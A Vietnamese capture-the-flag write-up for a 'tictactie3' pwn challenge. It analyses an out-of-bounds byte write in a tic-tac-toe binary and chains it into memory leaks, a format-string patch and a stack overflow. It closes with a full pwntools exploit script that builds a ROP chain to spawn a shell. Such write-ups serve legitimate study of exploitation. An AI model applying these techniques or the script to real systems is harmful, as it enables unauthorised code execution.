# WRITE-UP: TICTACTIE 3

## 1. Thông tin cơ bản & Cơ chế bảo vệ
* **Architecture:** 64-bit ELF, Stripped (Không có tên hàm).
* **Protections:** Full RELRO, Canary, NX, PIE (Bật TẤT CẢ các cơ chế bảo vệ).
* **Mục tiêu game:** Chơi Tic-tac-toe (Cờ caro 3x3). Trò chơi yêu cầu bạn phải đánh **hòa**, nếu ai thắng thì bạn sẽ thua. Nếu gian lận sẽ bị phát hiện và thoát game.

---

## 2. Phân tích lỗ hổng (Vulnerability Analysis)

### 2.1. Lỗi Out-of-Bounds (OOB) Write
Lỗ hổng cốt lõi của bài toán nằm ở đoạn kiểm tra tọa độ đánh cờ:
```c
// Nhập tọa độ (vd: a1)
cVar1 = (row - '1') * 3 + (col - 'a');

if ((((&DAT_001040c8)[(int)cVar1] != DAT_00104081) &&  // Ô chưa có cờ của mình
     ((&DAT_001040c8)[(int)cVar1] != DAT_00104082)) || // Ô chưa có cờ của máy
      ('\b' < cVar1) || (cVar1 < '\0')) {
    break; // Thoát vòng lặp kiểm tra
}
```
Nhìn qua có vẻ an toàn, nếu `cVar1` (offset) `< 0` hoặc `> 8`, chương trình sẽ **break**. 
**Nhưng:** Sau khi break khỏi vòng lặp kiểm tra, chương trình lại đi thẳng đến lệnh:
`(&DAT_001040c8)[(int)cVar1] = DAT_00104081;` *(Gán ký tự của mình vào offset đó)*.

=> **Hậu quả:** Bằng cách nhập các tọa độ lạ (chứa các ký tự đặc biệt), ta có thể **ghi đúng 1 byte** (chính là ký tự cờ ta chọn đầu game) vào bất cứ địa chỉ nào nằm xung quanh mảng bàn cờ `DAT_001040c8`.

### 2.2. Lỗi Stack Buffer Overflow (Nấp sau Format String)
Ở cuối ván, game hỏi: `Play again? (y/n): ` thông qua lệnh `scanf("%2s", &local_13);` (Giả sử là `%2s`).
Biến `local_13` nằm trên Stack. Nếu ta có thể gửi chuỗi dài hơn 2 bytes, ta sẽ gây ra lỗi Buffer Overflow để ghi đè Return Address.
Tuy nhiên, `scanf` bị giới hạn độ dài. Ta phải tìm cách phá vỡ format string này!

---

## 3. Quá trình Khai thác (Exploitation Steps)

### Bước 1: Vô hiệu hóa Anti-Cheat (Offset -70)
* **Vấn đề:** Máy tính đếm số cờ trên bàn. Nếu ta dùng 1 lượt đánh để ghi OOB ra ngoài bàn cờ, ta bị "mất cờ". Máy sẽ nhận ra cờ của nó nhiều hơn ta -> Báo lỗi `You're cheating!` và `exit`.
* **Cách giải quyết:** Biến lưu **Ký tự cờ của máy tính** nằm ở vị trí offset **`-70`** so với bàn cờ. Ngay ở lượt đầu tiên, ta OOB ghi đè biến này thành ký tự của chính mình.
* **Kết quả:** Kể từ đó, máy tính bị "ảo giác", nó sẽ liên tục đặt cờ của ta lên bàn cờ. Nó đếm cờ của ta và tưởng là cờ của nó => Anti-cheat bị phế võ công!

### Bước 2: Arbitrary Read - Leak PIE (Offset +16)
* Biến in bàn cờ `DAT_001040d8` (chứa con trỏ trỏ vào bàn cờ gốc) nằm ở offset **`+16`**.
* Ta chọn ký tự chơi là `\xd8`. Ghi OOB vào offset `16` (byte LSB của con trỏ).
* Con trỏ thay vì trỏ vào `...040c8` sẽ trỏ vào chính nó `...040d8`. Lượt tiếp theo, hàm in bàn cờ sẽ in ra các byte cấu tạo nên con trỏ này -> **Leak PIE Base**.

### Bước 3: Leak Libc, Stack và Canary
Khi đã có OOB Write và khả năng in bộ nhớ bất kỳ thông qua con trỏ `DAT_001040d8`, ta gặp một vấn đề: Nếu đè con trỏ từng byte một, giữa chừng game in bàn cờ ra sẽ bị **Segfault (Crash)** vì con trỏ bị gãy.
* **Khắc phục:** Tại offset **`-72`** có biến `DAT_00104080` dùng để quyết định có in bàn cờ ra màn hình hay không.
* **Chiến thuật an toàn:** 
  1. Ghi `\x00` vào offset `-72` (Tắt in bàn cờ).
  2. Ghi đè 6 bytes pointer `DAT_001040d8` trỏ tới `puts@GOT` (Leak Libc), rồi `environ` (Leak Stack), rồi tới địa chỉ `Canary`.
  3. Ghi `\x01` vào offset `-72` (Bật in bàn cờ lại) để hứng dữ liệu rò rỉ.

### Bước 4: Hack Format String để kích hoạt ROP (Offset -64)
Ta đã có Canary và Libc Base, nhưng biến nhận payload cuối trận chỉ cho phép nhập 2 bytes (`"%2s"`).
* Format string nằm ở biến `DAT_00104087`, cách bàn cờ offset **`-65`**. Tại `-65` là `%`, tại `-64` là `2`, tại `-63` là `s`.
* **Đòn quyết định:** Ta chọn ký tự chơi là chữ **`s`**. Bắn OOB vào offset **`-64`**.
* Format string biến đổi từ `"%2s\0"` thành **`"%ss\0"`**. Giới hạn độ dài của `scanf` đã bị xóa bỏ hoàn toàn!
* Bắn Payload: `Bù nhìn (3 bytes) + Canary + RBP (8 bytes) + ROP Chain (system("/bin/sh"))` thẳng vào câu hỏi `Play again?` -> **Pwned!**

---

## 4. Script Python Hoàn Chỉnh (Giải thuật chuẩn)

Dưới đây là mã nguồn exploit tự động giải quyết mọi chướng ngại vật (chống khoảng trắng của scanf, bypass anti-cheat, leak memory an toàn):

```python
from pwn import *

context.binary = "./tictactie3"
exe = ELF("./tictactie3")
libc = ELF("./libc.so.6")

p = process(['./ld-linux-x86-64.so.2', './tictactie3'], env={"LD_PRELOAD": "./libc.so.6"})

def get_coords(offset):
    """
    Toán học: Tính toán 2 ký tự input (row, col) để tạo ra một (Offset) âm/dương tùy ý.
    Loại bỏ TẤT CẢ các ký tự whitespace khiến scanf() bị ngắt giữa chừng.
    """
    bad_chars =[9, 10, 11, 12, 13, 32] 
    for row in range(33, 127):
        if row in bad_chars: continue
        col = offset + 244 - 3 * row
        if 33 <= col <= 126 and col not in bad_chars:
            return chr(col).encode() + chr(row).encode()
    for row in range(1, 255):
        if row in bad_chars: continue
        col = offset + 244 - 3 * row
        if 1 <= col <= 255 and col not in bad_chars:
            return bytes([col, row])
    log.error(f"Cannot find coords for offset {offset}")

def parse_board(raw_board):
    """ Rút trích 8 bytes bị rải rác trên màn hình bàn cờ """
    idx1 = raw_board.find(b"  1 | ")
    idx2 = raw_board.find(b"  2 | ")
    idx3 = raw_board.find(b"  3 | ")
    
    a1, b1, c1 = raw_board[idx1+6:idx1+7], raw_board[idx1+10:idx1+11], raw_board[idx1+14:idx1+15]
    a2, b2, c2 = raw_board[idx2+6:idx2+7], raw_board[idx2+10:idx2+11], raw_board[idx2+14:idx2+15]
    a3, b3 = raw_board[idx3+6:idx3+7], raw_board[idx3+10:idx3+11]
    return (a1 + b1 + c1 + a2 + b2 + c2 + a3 + b3).ljust(8, b'\x00')

def play_until_end(needs_send=True):
    """ Xả các lượt đánh cho đến khi game tự kết thúc """
    if needs_send: p.sendline(b"b.") 
    while True:
        prompt = p.recvuntil([b"Your move (a1-c3): ", b"Play again? (y/n): "])
        if b"Play again?" in prompt:
            p.sendline(b"y")
            break
        p.sendline(b"b.")

def write_pointer_and_leak(target_addr, num_bytes=6):
    """ Quy trình leak bộ nhớ an toàn (Tắt in bàn cờ -> Ghi Pointer -> Bật in bàn cờ) """
    # 1. Tắt in bàn cờ (Offset -72)
    p.sendlineafter(b"Your character? (X/O): ", b"\x00")
    p.sendlineafter(b"Your move first? (y/n): ", b"n")
    p.sendlineafter(b"Your move (a1-c3): ", b"<&")
    p.sendlineafter(b"Your move (a1-c3): ", get_coords(-72))
    play_until_end(needs_send=False) 
    
    # 2. Ghi đè Pointer (Offset 16)
    for i in range(num_bytes):
        byte = p64(target_addr)[i:i+1]
        p.sendlineafter(b"Your character? (X/O): ", byte)
        p.sendlineafter(b"Your move first? (y/n): ", b"n")
        p.sendlineafter(b"Your move (a1-c3): ", b"<&")
        p.sendlineafter(b"Your move (a1-c3): ", get_coords(16 + i))
        play_until_end(needs_send=False)
        
    # 3. Bật lại in bàn cờ để leak
    p.sendlineafter(b"Your character? (X/O): ", b"\x01")
    p.sendlineafter(b"Your move first? (y/n): ", b"n")
    p.sendlineafter(b"Your move (a1-c3): ", b"<&")
    p.sendlineafter(b"Your move (a1-c3): ", get_coords(-72))
    board_leak = p.recvuntil(b"Your move (a1-c3): ")
    leak = u64(parse_board(board_leak))
    play_until_end(needs_send=True)
    return leak

# ======================================================================
# GIAI ĐOẠN 1: LEAK PIE BASE
log.info("--- 1. LEAKING PIE BASE ---")
p.sendlineafter(b"Your character? (X/O): ", b"\xd8")
p.sendlineafter(b"Your move first? (y/n): ", b"n")
p.sendlineafter(b"Your move (a1-c3): ", b"<&") # Bypass Anti-Cheat
p.sendlineafter(b"Your move (a1-c3): ", b"q1") # Trỏ pointer vào chính nó

board_leak = p.recvuntil(b"Your move (a1-c3): ")
pie_base = u64(parse_board(board_leak)) - 0x40d8
exe.address = pie_base
log.success(f"PIE Base: {hex(pie_base)}")
play_until_end(needs_send=True)

# GIAI ĐOẠN 2 & 3: LEAK LIBC, STACK & CANARY
log.info("--- 2 & 3. LEAKING LIBC & STACK ---")
libc.address = write_pointer_and_leak(exe.got['puts'], 2) - libc.sym['puts']
log.success(f"Libc Base: {hex(libc.address)}")

stack_leak = write_pointer_and_leak(libc.sym['environ'], 6)
canary = write_pointer_and_leak(stack_leak - 0x140, 6) # Offset 0x140 tới Canary
log.success(f"Canary: {hex(canary)}")

# GIAI ĐOẠN 4: HACK FORMAT STRING & BUFFER OVERFLOW (ROP)
log.info("--- 4. EXECUTING ROP TO SHELL ---")
bad_chars =[b'\x09', b'\x0a', b'\x0b', b'\x0c', b'\x0d', b'\x20']
if any(b in p64(canary) for b in bad_chars):
    log.error("Xui xẻo: Canary chứa ký tự cách. Hãy chạy lại Script (Xác suất 2%)!")

rop = ROP(libc)
rop.raw(rop.ret) # Alignment movaps
rop.system(next(libc.search(b"/bin/sh\x00")))

payload = b"AAA" + p64(canary) + b"B"*8 + rop.chain()

# Dùng ký tự 's' để hóa phép "%2s" thành "%ss" (Vô hiệu hóa giới hạn nhập)
p.sendlineafter(b"Your character? (X/O): ", b"s")
p.sendlineafter(b"Your move first? (y/n): ", b"n")
p.sendlineafter(b"Your move (a1-c3): ", b"<&") # Bypass anti cheat
p.sendlineafter(b"Your move (a1-c3): ", b"B&") # OOB vào offset -64 (Format String)
p.sendlineafter(b"Your move (a1-c3): ", b"b.") # Thua game

# Gửi Payload vào câu hỏi Play again
p.sendlineafter(b"Play again? (y/n): ", payload)

p.interactive()
```